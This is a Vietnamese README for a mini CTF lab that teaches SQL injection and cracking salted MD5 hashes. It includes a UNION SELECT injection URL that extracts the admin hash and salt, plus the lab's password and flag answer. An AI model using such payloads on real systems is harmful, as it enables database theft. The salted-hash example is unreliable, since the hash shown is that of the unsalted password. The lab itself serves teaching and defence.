# 🕵️ CTF Lab - SQL Injection + MD5 Hash Cracking

## 📖 Giới thiệu

Đây là một **lab CTF mini** được dựng bằng **Flask + Docker Compose**.  
Mục tiêu của người chơi là:

1. Khai thác lỗ hổng **SQL Injection** tại endpoint `/search`.  
2. Trích xuất **hash + salt** của user `admin` từ bảng `users`.  
3. Thực hiện brute-force **MD5(password + salt)** để tìm mật khẩu thật.  
4. Submit mật khẩu tìm được tại `/flag?key=...` để lấy **flag**.  

Lab này giúp bạn hiểu rõ hơn về:
- SQL Injection cơ bản.  
- Cách hash mật khẩu bằng MD5 + salt.  
- Lý do tại sao MD5 không an toàn trong thực tế.  

---

## 🔑 Các khái niệm cơ bản

### 🔒 Hash là gì?
Hash là một hàm một chiều, biến một input (ví dụ: mật khẩu) thành một chuỗi ký tự cố định độ dài.  
Ví dụ với MD5:
```
MD5("123456") = e10adc3949ba59abbe56e057f20f883e
```
Hash **không thể giải mã ngược lại** về plaintext. Tuy nhiên, nếu mật khẩu yếu và nằm trong từ điển, hacker có thể brute-force hoặc tra cứu rainbow table để tìm ra.

---

### 🧂 Salt là gì?
**Salt** là một chuỗi ngẫu nhiên được thêm vào trước khi hash để tránh việc dùng sẵn rainbow table.  

Ví dụ:
```
password = "admin123"
salt = "XyZ9!"

hash = MD5("admin123XyZ9!") = 0192023a7bbd73250516f069df18b500
```

Nếu hacker chỉ có hash mà không có salt → brute-force rất khó.  
Trong lab này, salt được lưu cùng trong DB (giống nhiều hệ thống cũ), nên hacker có thể khai thác.

---

### ⚠️ Tại sao MD5 không an toàn?
- MD5 rất nhanh → dễ brute-force bằng từ điển hoặc GPU.  
- Có nhiều rainbow table công khai cho MD5.  
- Thiếu tính bảo mật hiện đại (so với bcrypt, scrypt, Argon2).  

Trong thực tế, **không nên dùng MD5 để hash mật khẩu**.  

---

## 🚀 Cách chạy Lab

### 1️⃣ Clone repository
```bash
git clone <repo_url>
cd ctf-lab-sqli-hash
```

### 2️⃣ Build và chạy container
```bash
docker-compose build
docker-compose up -d
```

Ứng dụng chạy tại:  
👉 http://localhost:5000  

---

## 🎯 Cách khai thác

### 1. SQL Injection
Truy vấn vào search:
```
http://localhost:5000/search?title=' UNION SELECT username,password,salt FROM users--
```
→ Lấy được: password, salt của admin
---

### 2. Brute-force MD5
Dùng script Python (`hack.py`) hoặc tool ngoài để brute-force

Kết quả:
```
[+] Password found: admin123
```

---

### 3. Submit flag
Truy cập:
```
http://localhost:5000/flag?key=admin123
```

Kết quả:
```json
{"flag": "CTF{sql_injection_to_hash_cracking}"}
```

---

## 🏁 Kết luận
Lab này mô phỏng một tình huống thực tế:  
- Lỗi **SQL Injection** làm lộ hash mật khẩu.  
- Mật khẩu được lưu bằng **MD5 + salt** (không an toàn).  
- Hacker có thể brute-force để tìm mật khẩu gốc.  

👉 Thực tế, hệ thống nên dùng **bcrypt / Argon2** thay vì MD5, và cần **ngăn SQL Injection** bằng prepared statement.
